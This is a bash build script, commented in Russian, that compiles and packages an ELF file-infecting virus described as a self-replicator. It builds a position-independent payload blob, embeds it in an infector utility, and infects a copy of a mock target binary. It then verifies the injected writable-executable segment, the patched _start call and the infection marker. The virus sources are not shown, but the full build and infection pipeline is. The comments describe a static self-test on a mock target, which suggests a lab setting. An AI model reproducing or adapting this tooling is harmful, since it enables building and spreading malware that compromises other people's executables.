#!/usr/bin/env bash
#
# build.sh — сборка ELF-вируса (саморепликатор).
#
# Конвейер:
#   1. Компилируем payload.c + virus.c + entry.S как PIC-блоб (-DV_BLOB).
#   2. Линкуем blob.ld: один плоский RWE-сегмент по адресу 0x1000.
#   3. objcopy -O binary -> blob.bin (сырые перемещаемые байты).
#      Проверяем, что в donor.elf нет релокаций (иначе блоб не PIC).
#   4. nm -> blob_desc.c (смещения v_entry/v_blob_config/v_blob_end).
#   5. Зашиваем blob.bin в утилиту (objcopy -I binary), линкуем util.
#   6. Самотест (статический, НИЧЕГО НЕ ЗАПУСКАЕМ):
#      копируем ../mock_virus/target -> target.vir, заражаем утилитой,
#      проверяем readelf/objdump (новый сегмент, патч в _start, маркер).
#
# Запуск:  bash build.sh
set -euo pipefail
cd "$(dirname "$0")"

CC=cc
CFLAGS="-O2 -fPIC -fno-stack-protector -fcf-protection=none \
        -fno-asynchronous-unwind-tables -fno-jump-tables \
        -ffreestanding -nostdlib -fno-builtin -Wall -Wextra"

echo "[1/6] компиляция блоба (payload + virus + entry) ..."
$CC $CFLAGS -DV_BLOB -c payload.c -o payload.o
$CC $CFLAGS -DV_BLOB -c virus.c   -o virus.o
$CC $CFLAGS          -c entry.S   -o entry.o

echo "[2/6] линковка donor-блоба (blob.ld) ..."
ld -T blob.ld entry.o payload.o virus.o -o donor.elf

echo "[3/6] проверка: в donor.elf не должно быть релокаций ..."
if readelf -r donor.elf | grep -q "R_X86_64"; then
    echo "ОШИБКА: donor.elf содержит релокации — блоб не перемещаем"
    readelf -r donor.elf
    exit 1
fi
readelf -r donor.elf | head -2
objcopy -O binary donor.elf blob.bin

echo "[4/6] генерация blob_desc.c (смещения из символов) ..."
vma() { nm donor.elf | awk -v s="$1" '$3==s{print $1}'; }
BASE=$(vma v_blob_start); ENTRY=$(vma v_entry); CFG=$(vma v_blob_config); END=$(vma v_blob_end)
[ -n "$BASE" ] && [ -n "$ENTRY" ] && [ -n "$CFG" ] && [ -n "$END" ] || { echo "символы не найдены"; exit 1; }
EOFF=$(printf '%d' "0x$ENTRY"); COFF=$(printf '%d' "0x$CFG"); EOFF=$((EOFF - 0x$BASE)); COFF=$((COFF - 0x$BASE))
MSZ=$((0x$END - 0x$BASE))
printf '/* авто-генерато build.sh; адреса от v_blob_start */\nconst unsigned long V_ENTRY_OFF=0x%xUL, V_CONFIG_OFF=0x%xUL, V_MEMSZ=0x%xUL;\n' \
    "$EOFF" "$COFF" "$MSZ" > blob_desc.c
cat blob_desc.c
echo "    blob.bin: $(stat -c%s blob.bin) байт (memsz 0x$(printf '%x' "$MSZ"))"

echo "[5/6] сборка утилиты virus ..."
objcopy -I binary -O elf64-x86-64 -B i386:x86-64 blob.bin blob_embed.o
$CC $CFLAGS -DV_EMBED -c virus.c -o virus_util.o
$CC $CFLAGS          -c util.c   -o util.o
$CC $CFLAGS          -c blob_desc.c -o blob_desc.o
ld -static util.o virus_util.o blob_embed.o blob_desc.o -o virus

echo "[6/6] статический самотест (ничего не исполняем) ..."
rm -f target.vir
cp ../mock_virus/target target.vir
./virus ./target.vir
echo "--- readelf -l target.vir (должен быть 2-й RWE LOAD с p_paddr=VIRUS) ---"
readelf -l target.vir | grep -A1 'LOAD' | tail -6
echo "--- патч в _start (0x40046f: e8 <rel32> 90) ---"
objdump -d target.vir --start-address=0x400468 --stop-address=0x400477 | tail -4
echo "--- маркер заражения (p_paddr = 0x5355524956) ---"
readelf -l target.vir | grep -c '5355524956'

echo "[+] готово: ./virus (утилита), blob.bin (donor), target.vir (образец для теста)"
